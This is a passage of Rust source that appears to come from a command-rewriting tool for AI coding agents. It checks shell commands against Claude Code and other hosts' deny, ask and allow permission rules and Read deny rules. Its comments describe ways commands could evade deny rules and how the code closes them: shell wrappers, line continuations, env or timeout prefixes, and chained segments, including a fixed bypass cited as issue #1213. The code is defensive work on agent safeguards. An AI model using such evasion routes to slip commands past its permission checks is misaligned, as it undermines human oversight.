use super::constants::{
    CLAUDE_DIR, CURSOR_DIR, DROID_DIR, DROID_HOME_ENV, DROID_SETTINGS_FILE, GEMINI_DIR,
    SETTINGS_JSON, SETTINGS_LOCAL_JSON,
};
use super::init::resolve_claude_dir;
use crate::core::user_dirs;
use crate::core::user_env;
use crate::core::utils::strip_leading_bom;
use crate::discover::lexer::{
    TokenKind, is_word_boundary_whitespace, redirect_takes_operand, resolve_word_text,
    split_for_permissions, split_for_wrappers, tokenize,
};
use crate::discover::registry;
#[cfg(test)]
use crate::discover::registry::MAX_MATCHING_PEELS;
use crate::discover::registry::{MatchingReadings, matching_readings};
use crate::discover::shell_wrapper::{is_shell_wrapper_candidate, parse_shell_wrapper};
use ignore::gitignore::{Gitignore, GitignoreBuilder};
use serde_json::Value;
use std::path::{Path, PathBuf};

/// Verdict from checking a command against Claude Code's permission rules.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum PermissionVerdict {
    /// An explicit allow rule matched — safe to auto-allow.
    Allow,
    /// A deny rule matched — pass through to Claude Code's native deny handling.
    Deny,
    /// An ask rule matched — rewrite the command but let Claude Code prompt the user.
    Ask,
    /// No rule matched — default to ask (matches Claude Code's least-privilege default).
    Default,
    /// A deny rule matched inside a shell wrapper's script, or an ask seen
    /// only once a line continuation is joined — RTK neither rewrites nor
    /// decides.
    Defer,
}

/// Check `cmd` against Claude Code's deny/ask/allow permission rules.
///
/// Precedence: Deny > Defer > Ask > Allow > Default (ask).
/// Returns `Default` when no rules match — callers should treat this as ask
/// to match Claude Code's least-privilege default.
pub fn check_command(cmd: &str) -> PermissionVerdict {
    check_command_for(cmd, Host::Claude)
}

/// The agent host whose own permission settings should be consulted.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Host {
    Claude,
    Codex,
    Trae,
    Cursor,
    Gemini,
    Droid,
    Vibe,
    Antigravity,
    OpenCode,
}

pub fn check_command_for(cmd: &str, host: Host) -> PermissionVerdict {
    check_command_for_agent(cmd, host, None)
}

pub fn check_command_for_agent(cmd: &str, host: Host, agent: Option<&str>) -> PermissionVerdict {
    if host == Host::OpenCode {
        let rules = super::permissions_opencode::load_opencode_rules(agent);
        return super::permissions_opencode::check_command_with_opencode_rules(cmd, &rules);
    }
    let (deny_rules, ask_rules, allow_rules) = load_rules_for(host);
    let (_, transparent_prefixes) = crate::core::config::hook_rewrite_params();
    check_command_with_rules_and_prefixes(
        cmd,
        &deny_rules,
        &ask_rules,
        &allow_rules,
        &transparent_prefixes,
    )
}

/// Whether one of the user's `ask` rules is what makes this command ask, as
/// opposed to a construct RTK cannot attest (a shell wrapper, a substitution).
#[cfg(feature = "engine")]
pub(crate) fn ask_rule_applies(cmd: &str, host: Host, prefixes: &[String]) -> bool {
    let (deny_rules, ask_rules, allow_rules) = load_rules_for(host);
    ask_rule_decides(cmd, &deny_rules, &ask_rules, &allow_rules, prefixes)
}

#[cfg(feature = "engine")]
fn ask_rule_decides(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    prefixes: &[String],
) -> bool {
    let verdict = |asks: &[String]| {
        check_command_with_rules_and_prefixes(cmd, deny_rules, asks, allow_rules, prefixes)
    };
    verdict(ask_rules) == PermissionVerdict::Ask && verdict(&[]) != PermissionVerdict::Ask
}

/// Whether RTK can show that nothing it is about to wrap could escape a deny
/// rule.
///
/// The fish wrap hands a script to a *different* shell, where RTK's own
/// segmenters cannot say which commands run — fish starts one in places bash
/// has no grammar for, and resolves words at run time. It also puts *every*
/// command of the script inside one quoted argument, which is what makes it
/// different from an ordinary rewrite: a host's own rule on a command RTK
/// never rewrites still fires today, and would not fire on the wrapped form.
///
/// So the wrap is offered on one host only, Claude Code's own hook: RTK reads
/// its settings files, and the hook asks explicitly for every wrap it builds, so no
/// allow rule matching `rtk` can run the script unprompted. See
/// [`ClaudeHookPermissions::deny_rules`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum DenyRules {
    /// Every settings file RTK reads parsed, and none carries a deny rule.
    NoneConfigured,
    /// Anything else: a deny rule is present, a file could not be parsed, or
    /// this caller is not the Claude hook.
    Unattested,
}

impl DenyRules {
    /// True only for [`DenyRules::NoneConfigured`].
    pub(crate) fn permit_wrap(self) -> bool {
        self == Self::NoneConfigured
    }
}

/// One Claude settings scan, shared by the verdict and lazy wrap attestation.
///
/// The settings files [`load_permission_rules`] reads are the rules RTK can
/// see, not all of Claude Code's: `--settings`, `--disallowedTools` and the
/// project the agent has `cd`'d away from never reach the
/// hook, which is why every wrap is also an explicit ask. Within what RTK can
/// see, an empty deny list is evidence only when RTK read and parsed every
/// one of those files. A file it had to skip may name the rule that matters.
///
/// "No deny rule" means no entry under `permissions.deny` at all, not "no
/// entry this gate understands": `Bash` on its own denies every Bash call,
/// and `append_bash_rules` keeps only the `Bash(…)` forms, so counting the
/// extracted patterns would read a configured user as an unconfigured one.
///
/// No other caller gets this answer, and the reasons differ per host rather
/// than being one oversight:
///
/// - Gemini's loader reads `tools.allowed` and `tools.confirmationRequired`
///   only, and never produces a deny rule, so its exclude lists are invisible
///   here;
/// - Droid's built-in defaults are deliberately not mirrored, so an empty
///   `commandDenylist` says nothing about what Droid refuses;
/// - Cursor's loader reads the global `cli-config.json`, while the host also
///   applies its project config;
/// - Copilot resolves to [`Host::Claude`] for its verdict, but judges the
///   returned command with its own allowlist flow;
/// - OpenCode re-evaluates its own patterns against the string RTK hands back;
/// - Codex, Trae, Vibe and Antigravity have no RTK-side rule source at all;
/// - `rtk rewrite` reads Claude's rules for delegates that do not prompt on
///   exit 3 at all (`hooks/pi/rtk.ts`, `hooks/hermes/rtk-rewrite`), and
///   OpenClaw matches its exec checks against the returned string.
pub(crate) struct ClaudeHookPermissions {
    pub(crate) verdict: PermissionVerdict,
    scan: SettingsScan,
}

impl ClaudeHookPermissions {
    /// Consulted only after the command passes the fish wrapper's gates.
    pub(crate) fn deny_rules(&self) -> DenyRules {
        if self.scan.every_file_read && !self.scan.any_deny_entry {
            DenyRules::NoneConfigured
        } else {
            DenyRules::Unattested
        }
    }
}

/// Read the Claude hook's rules once, retaining the raw deny-entry and read
/// status needed if the decision later considers a fish wrap.
pub(crate) fn check_claude_hook_command(cmd: &str, cwd: Option<&str>) -> ClaudeHookPermissions {
    let mut scan = SettingsScan::default();
    let (deny_rules, ask_rules, allow_rules) =
        load_permission_rules_tracking_files(&get_settings_files(), &mut scan);
    let (_, transparent_prefixes) = crate::core::config::hook_rewrite_params();
    let mut verdict = check_command_with_rules_and_prefixes(
        cmd,
        &deny_rules,
        &ask_rules,
        &allow_rules,
        &transparent_prefixes,
    );
    if !matches!(verdict, PermissionVerdict::Deny | PermissionVerdict::Defer)
        && !scan.read_deny_rules.is_empty()
    {
        let cwd_path = cwd
            .map(PathBuf::from)
            .or_else(|| user_dirs::current_dir().ok())
            .unwrap_or_else(|| PathBuf::from("."));
        let home = user_dirs::home();
        match scan_read_command(cmd, &scan.read_deny_rules, &cwd_path, home.as_deref()) {
            ReadScan::Denied => verdict = PermissionVerdict::Deny,
            ReadScan::Unresolved => verdict = PermissionVerdict::Defer,
            ReadScan::Clear => {}
        }
    }
    ClaudeHookPermissions { verdict, scan }
}

/// What [`load_permission_rules_tracking`] saw besides the rules themselves.
struct SettingsScan {
    /// Every settings file that exists was opened, decoded and parsed.
    every_file_read: bool,
    /// At least one entry appears under `permissions.deny`, whatever its tool.
    any_deny_entry: bool,
    /// `Read(...)` entries from `permissions.deny`, kept with the directory a
    /// settings-relative `/` pattern is anchored at.
    read_deny_rules: Vec<ReadDenyRule>,
}

impl Default for SettingsScan {
    fn default() -> Self {
        Self {
            every_file_read: true,
            any_deny_entry: false,
            read_deny_rules: Vec::new(),
        }
    }
}

/// Load `host`'s deny/ask/allow Bash rules from disk, doing the settings-file I/O
/// exactly once.
///
/// Every caller reads its rules through here and keeps them: a verdict needs
/// all three, and a caller that checks many commands against the same host in
/// a loop (e.g.
/// `rtk discover` scanning thousands of transcript commands) reuses them per
/// command instead of re-reading every settings file from
/// disk on every single call.
pub(crate) fn load_rules_for(host: Host) -> (Vec<String>, Vec<String>, Vec<String>) {
    match host {
        Host::Claude => load_permission_rules(),
        Host::Cursor => load_cursor_rules(),
        Host::Gemini => load_gemini_rules(),
        Host::Droid => load_droid_rules(),
        // Hosts with no RTK-side rule source. Codex enforces its native
        // execution rules after updatedInput. Do not interpret these hosts'
        // rules as Claude Bash patterns or borrow another host's settings.
        // No RTK-side match means Default, not an explicit Allow.
        Host::Codex | Host::Trae | Host::Vibe | Host::Antigravity => {
            (Vec::new(), Vec::new(), Vec::new())
        }
        Host::OpenCode => (Vec::new(), Vec::new(), Vec::new()),
    }
}

/// Internal implementation allowing tests to inject rules without file I/O.
#[cfg(test)]
pub(crate) fn check_command_with_rules(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
) -> PermissionVerdict {
    check_command_with_rules_and_prefixes(cmd, deny_rules, ask_rules, allow_rules, &[])
}

/// `check_command_with_rules` with the `transparent_prefixes` the rewrite
/// strips, so a wrapper behind one of them is gated where the rewrite reaches it.
pub(crate) fn check_command_with_rules_and_prefixes(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    transparent_prefixes: &[String],
) -> PermissionVerdict {
    let verdict = verdict_with_rules(
        cmd,
        deny_rules,
        ask_rules,
        allow_rules,
        transparent_prefixes,
    );
    if matches!(verdict, PermissionVerdict::Defer | PermissionVerdict::Deny) || !cmd.contains('\\')
    {
        return verdict;
    }
    // Bash deletes a continuation; the rewrite replaces it with a space.
    let bash_joined = cmd.replace("\\\n", "");
    let space_joined = registry::collapse_line_continuations(cmd);
    let joined_verdicts: Vec<PermissionVerdict> = [bash_joined.as_str(), space_joined.as_ref()]
        .into_iter()
        .filter(|joined| *joined != cmd)
        .map(|joined| verdict_with_rules(joined, deny_rules, ask_rules, &[], transparent_prefixes))
        .collect();
    if joined_verdicts.contains(&PermissionVerdict::Deny) {
        return PermissionVerdict::Deny;
    }
    let ruled_once_joined = joined_verdicts
        .iter()
        .any(|joined_verdict| match joined_verdict {
            PermissionVerdict::Defer => true,
            // A line that already asks keeps its verdict.
            PermissionVerdict::Ask => verdict != PermissionVerdict::Ask,
            _ => false,
        });
    if ruled_once_joined {
        PermissionVerdict::Defer
    } else {
        verdict
    }
}

fn verdict_with_rules(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    transparent_prefixes: &[String],
) -> PermissionVerdict {
    let segments = split_compound_command(cmd);
    // Each segment read every way a deny or ask rule may name it, once: as
    // written, then without the grammar a split leaves behind (`{`, `!`,
    // `(`), then past each assignment or wrapper in turn — `HUSKY=0 git
    // push`, `timeout 30 git push` and `{ env HUSKY=0 git push; }` are all
    // `git push` to a rule that names it, and the last is `HUSKY=0 git push`
    // too. Allow does not get these readings, so they can never make a
    // verdict looser. With no deny or ask rule there is nothing to read them
    // for, and none are taken.
    let reads_past_prefixes = !deny_rules.is_empty() || !ask_rules.is_empty();
    let readings: Vec<(&str, Option<MatchingReadings<'_>>)> = segments
        .iter()
        .map(|segment| {
            let segment = segment.trim();
            let peeled =
                reads_past_prefixes.then(|| matching_readings(strip_grammar_residue(segment)));
            (segment, peeled)
        })
        .collect();
    let matches_any = |segment: &str, peeled: &Option<MatchingReadings<'_>>, pattern: &str| {
        let readings = peeled.iter().flat_map(|peeled| peeled.readings.iter());
        command_matches_pattern(segment, pattern)
            || readings
                .filter(|reading| **reading != segment)
                .any(|reading| command_matches_pattern(reading, pattern))
    };

    // Deny takes highest priority and pre-empts every other construct.
    for (segment, peeled) in &readings {
        if deny_rules
            .iter()
            .any(|pattern| matches_any(segment, peeled, pattern))
        {
            return PermissionVerdict::Deny;
        }
    }

    let transparent_prefixes = registry::normalize_transparent_prefixes(transparent_prefixes);
    let joined = registry::collapse_line_continuations(cmd);
    let wrapper_segments = split_for_wrappers(&joined);
    if let Some(verdict) =
        check_shell_wrapper_permissions(&wrapper_segments, deny_rules, &transparent_prefixes)
    {
        return verdict;
    }

    // Can't decompose substitution / file-target redirects — never auto-allow.
    if crate::discover::lexer::contains_unattestable_construct(cmd) {
        return PermissionVerdict::Ask;
    }

    let mut any_ask = false;
    // Every non-empty segment must independently match an allow rule for the
    // compound command to receive Allow. See issue #1213: previously a single
    // matching segment escalated the entire chain to Allow, enabling bypass.
    let mut all_segments_allowed = true;
    let mut saw_segment = false;

    for (segment, peeled) in &readings {
        if segment.is_empty() {
            continue;
        }
        saw_segment = true;

        // Ask — if any segment matches an ask rule, the final verdict is Ask.
        // A segment whose prefixes ran past the peel's cap hides a command
        // no deny or ask rule was matched against, so it asks too.
        if !any_ask {
            any_ask = peeled.as_ref().is_some_and(|peeled| !peeled.complete)
                || ask_rules
                    .iter()
                    .any(|pattern| matches_any(segment, peeled, pattern));
        }

        // Allow — every non-empty segment must match an allow rule independently.
        // As soon as one segment fails to match, the entire chain loses Allow status.
        if all_segments_allowed {
            let matched = allow_rules
                .iter()
                .any(|pattern| command_matches_pattern(segment, pattern));
            if !matched {
                all_segments_allowed = false;
            }
        }
    }

    // Precedence: Deny > Defer > Ask > Allow > Default (ask).
    // Allow requires (1) at least one segment seen, (2) all segments matched, (3) non-empty rules.
    if any_ask {
        PermissionVerdict::Ask
    } else if saw_segment && all_segments_allowed && !allow_rules.is_empty() {
        PermissionVerdict::Allow
    } else {
        PermissionVerdict::Default
    }
}

fn check_shell_wrapper_permissions(
    segments: &[&str],
    deny_rules: &[String],
    transparent_prefixes: &[String],
) -> Option<PermissionVerdict> {
    let mut contains_shell_wrapper = false;
    for segment in segments {
        for (depth, position) in registry::shell_wrapper_positions(segment, transparent_prefixes)
            .into_iter()
            .enumerate()
        {
            let Some(wrapper) = parse_shell_wrapper(position) else {
                if depth == 0 {
                    contains_shell_wrapper |= is_shell_wrapper_candidate(position);
                }
                continue;
            };
            if depth == 0 {
                contains_shell_wrapper = true;
            }
            let Some(script) = wrapper.script(position) else {
                continue;
            };
            // Both spellings, exactly as the outer loop above: a segment can open
            // with grammar that is not part of the command (`! rm …`, `{ rm …`),
            // and a rule naming the command has to reach it there too.
            let inner_denied = split_for_permissions(script).iter().any(|inner_segment| {
                let inner_segment = inner_segment.trim();
                let readings = registry::shell_wrapper_positions(
                    strip_grammar_residue(inner_segment),
                    transparent_prefixes,
                );
                std::iter::once(inner_segment)
                    .chain(readings)
                    .any(|reading| {
                        deny_rules
                            .iter()
                            .any(|pattern| command_matches_pattern(reading, pattern))
                    })
            });
            if inner_denied {
                return Some(PermissionVerdict::Defer);
            }
        }
    }

    // A quoted shell script hides a second parsing boundary from the host rule.
    // Rewriting it is useful, but RTK must never turn that into auto-approval.
    contains_shell_wrapper.then_some(PermissionVerdict::Ask)
}

/// Load deny, ask, and allow Bash rules from all Claude Code settings files.
///
/// Files read (in order, later files do not override earlier ones — all are merged):
/// 1. `$PROJECT_ROOT/.claude/settings.json`
/// 2. `$PROJECT_ROOT/.claude/settings.local.json`
/// 3. `~/.claude/settings.json`
/// 4. `~/.claude/settings.local.json`
/// 5. the platform's Claude Code `managed-settings.json`
///
/// Missing and empty files are skipped. A file that exists but cannot be read
/// or parsed may hold deny rules that can no longer be applied, so it fails
/// closed: a warning is printed and every command gets at least `Ask`.
fn load_permission_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    load_permission_rules_tracking_files(&get_settings_files(), &mut SettingsScan::default())
}

#[cfg(test)]
fn load_permission_rules_from(paths: &[PathBuf]) -> (Vec<String>, Vec<String>, Vec<String>) {
    load_permission_rules_tracking(paths, &mut SettingsScan::default())
}

/// [`load_permission_rules_from`], recording in `scan` what the walk saw
/// besides the rules it extracts: a file it could not read or parse, and
/// whether any deny entry exists at all.
///
/// Both are the difference between "this user configured no deny rule" and
/// "RTK saw none" — see [`ClaudeHookPermissions::deny_rules`]. The rules
/// themselves are unaffected: the fail-closed `ask *` a skipped file
/// contributes is the same either way.
#[cfg(test)]
fn load_permission_rules_tracking(
    paths: &[PathBuf],
    scan: &mut SettingsScan,
) -> (Vec<String>, Vec<String>, Vec<String>) {
    let files = paths
        .iter()
        .map(|path| SettingsFile {
            read_anchor: path
                .parent()
                .map(Path::to_path_buf)
                .unwrap_or_else(|| PathBuf::from("/")),
            path: path.clone(),
        })
        .collect::<Vec<_>>();
    load_permission_rules_tracking_files(&files, scan)
}

fn load_permission_rules_tracking_files(
    files: &[SettingsFile],
    scan: &mut SettingsScan,
) -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny_rules = Vec::new();
    let mut ask_rules = Vec::new();
    let mut allow_rules = Vec::new();

    for file in files {
        let path = &file.path;
        let content = match std::fs::read_to_string(path) {
            Ok(content) => content,
            // A file that is not there denies nothing. One that is there and
            // could not be read — permissions, or bytes that are not UTF-8 —
            // may hold anything.
            Err(e)
                if matches!(
                    e.kind(),
                    std::io::ErrorKind::NotFound | std::io::ErrorKind::NotADirectory
                ) =>
            {
                continue;
            }
            Err(e) => {
                eprintln!(
                    "[rtk] warning: failed to read permissions from {}: {}",
                    path.display(),
                    e
                );
                ask_rules.push("*".to_string());
                scan.every_file_read = false;
                continue;
            }
        };
        let content = strip_leading_bom(&content);
        if content.trim().is_empty() {
            continue;
        }
        let Ok(json) = crate::core::utils::from_json_str::<Value>(content) else {
            eprintln!(
                "[rtk] warning: failed to parse permissions from {}",
                path.display()
            );
            ask_rules.push("*".to_string());
            scan.every_file_read = false;
            continue;
        };
        let Some(permissions) = json.get("permissions") else {
            continue;
        };

        scan.any_deny_entry |= permissions
            .get("deny")
            .and_then(Value::as_array)
            .is_some_and(|rules| !rules.is_empty());
        append_bash_rules(permissions.get("deny"), &mut deny_rules);
        append_bash_rules(permissions.get("ask"), &mut ask_rules);
        append_bash_rules(permissions.get("allow"), &mut allow_rules);
        append_read_deny_rules(
            permissions.get("deny"),
            &file.read_anchor,
            &mut scan.read_deny_rules,
        );
    }

    (deny_rules, ask_rules, allow_rules)
}

/// Extract Bash-scoped patterns from a JSON array and append them to `target`.
///
/// Only rules with a `Bash(...)` prefix are kept. Non-Bash rules (e.g. `Read(...)`) are ignored.
fn append_bash_rules(rules_value: Option<&Value>, target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr {
        if let Some(s) = rule.as_str()
            && s.starts_with("Bash(")
        {
            target.push(extract_bash_pattern(s).to_string());
        }
    }
}

/// One `Read(...)` pattern from `permissions.deny` and the directory Claude
/// Code anchors its settings-relative `/` form at.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ReadDenyRule {
    pattern: String,
    anchor: PathBuf,
}

/// Extract Read-scoped deny patterns from a JSON array and append them to `target`.
fn append_read_deny_rules(
    rules_value: Option<&Value>,
    anchor: &Path,
    target: &mut Vec<ReadDenyRule>,
) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr {
        let Some(rule) = rule.as_str() else {
            continue;
        };
        // A bare `Read` removes the path specifier entirely: it denies every
        // read, so spell it as the absolute match-everything glob.
        let pattern = if rule == "Read" {
            Some("//**")
        } else {
            rule.strip_prefix("Read(").and_then(|s| s.strip_suffix(')'))
        };
        if let Some(pattern) = pattern {
            target.push(ReadDenyRule {
                pattern: pattern.to_string(),
                anchor: anchor.to_path_buf(),
            });
        }
    }
}

/// One settings file plus the anchor for its `/relative` Read patterns. User
/// settings anchor at the Claude configuration directory; project and managed
/// settings anchor at the primary project directory when Claude reports it.
struct SettingsFile {
    path: PathBuf,
    read_anchor: PathBuf,
}

/// Return the ordered Claude Code settings files to check, each with the
/// anchor its Read patterns use.
fn get_settings_files() -> Vec<SettingsFile> {
    let project_root = find_project_root();
    let project_anchor = user_dirs::env_path("CLAUDE_PROJECT_DIR")
        .map(PathBuf::from)
        .or_else(|| project_root.clone())
        .or_else(|| user_dirs::current_dir().ok())
        .unwrap_or_else(|| PathBuf::from("/"));
    let mut files = Vec::new();

    if let Some(root) = project_root {
        for file in [SETTINGS_JSON, SETTINGS_LOCAL_JSON] {
            files.push(SettingsFile {
                path: root.join(CLAUDE_DIR).join(file),
                read_anchor: project_anchor.clone(),
            });
        }
    }
    if let Ok(claude_dir) = resolve_claude_dir() {
        for file in [SETTINGS_JSON, SETTINGS_LOCAL_JSON] {
            files.push(SettingsFile {
                path: claude_dir.join(file),
                read_anchor: claude_dir.clone(),
            });
        }
    }
    files.push(SettingsFile {
        path: managed_settings_path(),
        read_anchor: project_anchor,
    });
    files
}

fn managed_settings_path() -> PathBuf {
    if let Some(dir) = user_dirs::env_path("CLAUDE_CODE_MANAGED_SETTINGS_PATH")
        && !dir.is_empty()
    {
        return PathBuf::from(dir).join("managed-settings.json");
    }
    default_managed_settings_path()
}

#[cfg(test)]
fn default_managed_settings_path() -> PathBuf {
    crate::core::test_isolation::root().join("managed-settings.json")
}

#[cfg(all(not(test), target_os = "macos"))]
fn default_managed_settings_path() -> PathBuf {
    PathBuf::from("/Library/Application Support/ClaudeCode/managed-settings.json")
}

#[cfg(all(not(test), target_os = "windows"))]
fn default_managed_settings_path() -> PathBuf {
    PathBuf::from(r"C:\Program Files\ClaudeCode\managed-settings.json")
}

#[cfg(all(not(test), not(target_os = "macos"), not(target_os = "windows")))]
fn default_managed_settings_path() -> PathBuf {
    PathBuf::from("/etc/claude-code/managed-settings.json")
}

/// What a shell command's file operands show about the configured Read denies.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ReadScan {
    /// No statically resolved operand is denied, and nothing needs runtime expansion.
    Clear,
    /// At least one statically resolved operand is denied.
    Denied,
    /// A word that may be a path needs shell expansion RTK cannot perform, so
    /// the original command must reach Claude Code's own permission check.
    Unresolved,
}

enum ShellItem {
    Word(String),
    Redirect(String),
    Boundary,
}

fn flush_shell_word(
    cmd: &str,
    start: &mut Option<usize>,
    end: &mut usize,
    items: &mut Vec<ShellItem>,
) {
    if let Some(start_offset) = start.take() {
        items.push(ShellItem::Word(cmd[start_offset..*end].to_string()));
    }
}

/// Coalesce adjacent lexer fragments into shell words while retaining the
/// operators needed to tell command position and redirection operands apart.
fn shell_items(cmd: &str) -> Vec<ShellItem> {
    let mut items = Vec::new();
    let mut word_start = None;
    let mut word_end = 0;
    for tok in tokenize(cmd) {
        if tok.kind == TokenKind::Redirect {
            flush_shell_word(cmd, &mut word_start, &mut word_end, &mut items);
            items.push(ShellItem::Redirect(tok.value));
            continue;
        }
        if matches!(tok.kind, TokenKind::Operator | TokenKind::Pipe(_)) {
            flush_shell_word(cmd, &mut word_start, &mut word_end, &mut items);
            items.push(ShellItem::Boundary);
            continue;
        }
        if word_start.is_some_and(|_| tok.offset != word_end) {
            flush_shell_word(cmd, &mut word_start, &mut word_end, &mut items);
        }
        if word_start.is_none() {
            word_start = Some(tok.offset);
        }
        word_end = tok.offset + tok.value.len();
    }
    flush_shell_word(cmd, &mut word_start, &mut word_end, &mut items);
    items
}

struct ReadOperand {
    raw: String,
    text: String,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum RedirectOperand {
    None,
    File,
    HeredocDelimiter,
}

#[derive(Default)]
struct ExtractedReadOperands {
    operands: Vec<ReadOperand>,
    unresolved: bool,
}

fn push_read_operand(raw: &str, extracted: &mut ExtractedReadOperands) {
    if raw.is_empty() {
        return;
    }
    if has_dynamic_expansion(raw) {
        extracted.unresolved = true;
        return;
    }
    let text = resolve_word_text(raw);
    if text.is_empty() {
        return;
    }
    extracted.operands.push(ReadOperand {
        raw: raw.to_string(),
        text,
    });
}

/// Extract every word that could name a file without knowing which command
/// consumes it: positional arguments, input-redirection targets, and the value
/// of long `--flag=value` forms. This intentionally over-approximates file
/// operands; a false positive leaves the original command in place, while a
/// false negative would hide a denied read inside an RTK rewrite.
fn extract_read_operands(cmd: &str) -> ExtractedReadOperands {
    let mut extracted = ExtractedReadOperands::default();
    let mut command_position = true;
    let mut redirect_operand = RedirectOperand::None;

    for item in shell_items(cmd) {
        match item {
            ShellItem::Boundary => {
                command_position = true;
                redirect_operand = RedirectOperand::None;
            }
            ShellItem::Redirect(value) => {
                redirect_operand = if value
                    .trim_start_matches(|c: char| c.is_ascii_digit())
                    .starts_with("<<")
                {
                    RedirectOperand::HeredocDelimiter
                } else if redirect_takes_operand(&value) {
                    RedirectOperand::File
                } else {
                    RedirectOperand::None
                };
            }
            ShellItem::Word(raw) if redirect_operand != RedirectOperand::None => {
                let file_operand = redirect_operand == RedirectOperand::File;
                redirect_operand = RedirectOperand::None;
                if file_operand {
                    push_read_operand(&raw, &mut extracted);
                }
            }
            ShellItem::Word(raw) if command_position => {
                if is_assignment_word(&raw) {
                    continue;
                }
                command_position = false;
            }
            ShellItem::Word(raw) => {
                if raw == "--" {
                    continue;
                }
                if raw.starts_with("--") {
                    if let Some((_, value)) = raw.split_once('=') {
                        push_read_operand(value, &mut extracted);
                    }
                    continue;
                }
                if raw.starts_with('-') && raw != "-" {
                    if let Some(value) = raw.strip_prefix("-f")
                        && !value.is_empty()
                    {
                        push_read_operand(value, &mut extracted);
                    }
                    continue;
                }
                push_read_operand(&raw, &mut extracted);
            }
        }
    }
    extracted
}

fn is_assignment_word(raw: &str) -> bool {
    let Some((name, _)) = raw.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    chars
        .next()
        .is_some_and(|c| c == '_' || c.is_ascii_alphabetic())
        && chars.all(|c| c == '_' || c.is_ascii_alphanumeric())
}

/// Quote-aware detection of runtime expansion in a shell word. Quoted `*` and
/// `?` are literal; inside double quotes `$` and backticks still expand.
fn has_dynamic_expansion(raw: &str) -> bool {
    let bytes = raw.as_bytes();
    let mut quote = None;
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        match quote {
            Some(b'\'') => {
                if b == b'\'' {
                    quote = None;
                }
            }
            Some(b'"') => match b {
                b'\\' => i += 1,
                b'"' => quote = None,
                b'$' | b'`' => return true,
                _ => {}
            },
            _ => match b {
                b'\\' => i += 1,
                b'\'' | b'"' => quote = Some(b),
                b'$' | b'`' | b'*' | b'?' | b'[' | b'{' | b'}' => return true,
                _ => {}
            },
        }
        i += 1;
    }
    false
}

struct CompiledReadRule {
    root: String,
    matcher: Gitignore,
}

fn compile_read_rules(
    rules: &[ReadDenyRule],
    cwd: &str,
    home: Option<&str>,
) -> Vec<CompiledReadRule> {
    rules
        .iter()
        .filter_map(|rule| compile_read_rule(rule, cwd, home))
        .collect()
}

fn compile_read_rule(
    rule: &ReadDenyRule,
    cwd: &str,
    home: Option<&str>,
) -> Option<CompiledReadRule> {
    let pattern = rule.pattern.trim();
    if pattern.is_empty() {
        return None;
    }

    let (root, line) = if pattern.starts_with("//") {
        // Claude writes absolute paths with one extra slash: Read(//home/u/x)
        // names /home/u/x. Keep that leading slash in the gitignore pattern.
        (
            "/".to_string(),
            normalize_pattern_absolute_posix(&pattern[1..])?,
        )
    } else if pattern == "~" || pattern.starts_with("~/") {
        let home = home?;
        let suffix = pattern.get(1..).unwrap_or_default();
        let joined = format!("{}{}", home.trim_end_matches('/'), suffix);
        ("/".to_string(), normalize_pattern_absolute_posix(&joined)?)
    } else if pattern.starts_with('/') {
        let anchor = normalize_path_string(&rule.anchor).unwrap_or_else(|| cwd.to_string());
        let joined = format!(
            "{}/{}",
            anchor.trim_end_matches('/'),
            pattern.trim_start_matches('/')
        );
        ("/".to_string(), normalize_pattern_absolute_posix(&joined)?)
    } else {
        (cwd.to_string(), relative_read_pattern(pattern)?)
    };

    let mut builder = GitignoreBuilder::new(Path::new(&root));
    builder.add_line(None, &line).ok()?;
    let matcher = builder.build().ok()?;
    if matcher.is_empty() {
        return None;
    }
    Some(CompiledReadRule { root, matcher })
}

/// Claude documents `dir/**` as matching that directory at any depth. The
/// gitignore matcher anchors such a pattern at the cwd instead, so preserve
/// Claude's one-component form by adding the `**/` prefix Claude describes.
fn relative_read_pattern(pattern: &str) -> Option<String> {
    let mut line = pattern;
    while let Some(rest) = line.strip_prefix("./") {
        line = rest;
    }
    if line.is_empty() {
        return None;
    }
    if let Some(base) = line.strip_suffix("/**")
        && !base.is_empty()
        && !base.contains('/')
        && !base.contains(['*', '?', '['])
    {
        return Some(format!("**/{line}"));
    }
    Some(line.to_string())
}

fn scan_read_command(
    cmd: &str,
    rules: &[ReadDenyRule],
    cwd: &Path,
    home: Option<&Path>,
) -> ReadScan {
    if rules.is_empty() {
        return ReadScan::Clear;
    }
    let extracted = extract_read_operands(cmd);
    let mut unresolved = extracted.unresolved;
    if extracted.operands.is_empty() {
        return if unresolved {
            ReadScan::Unresolved
        } else {
            ReadScan::Clear
        };
    }
    let Some(cwd) = normalize_path_string(cwd) else {
        return ReadScan::Unresolved;
    };
    let home_string = home.and_then(normalize_path_string);
    let compiled = compile_read_rules(rules, &cwd, home_string.as_deref());
    if compiled.is_empty() {
        return ReadScan::Clear;
    }

    for operand in &extracted.operands {
        match resolve_operand_path(operand, &cwd, home_string.as_deref()) {
            Ok(path)
                if compiled
                    .iter()
                    .any(|rule| compiled_read_rule_matches(rule, &path)) =>
            {
                return ReadScan::Denied;
            }
            Ok(_) => {}
            Err(()) => unresolved = true,
        }
    }

    if unresolved {
        ReadScan::Unresolved
    } else {
        ReadScan::Clear
    }
}

fn compiled_read_rule_matches(rule: &CompiledReadRule, candidate: &str) -> bool {
    if rule.root != "/" && !path_within(&rule.root, candidate) {
        return false;
    }
    rule.matcher
        .matched(Path::new(candidate), false)
        .is_ignore()
}

fn path_within(root: &str, path: &str) -> bool {
    if root == "/" {
        return path.starts_with('/');
    }
    let root = root.trim_end_matches('/');
    path == root
        || path
            .strip_prefix(root)
            .is_some_and(|rest| rest.starts_with('/'))
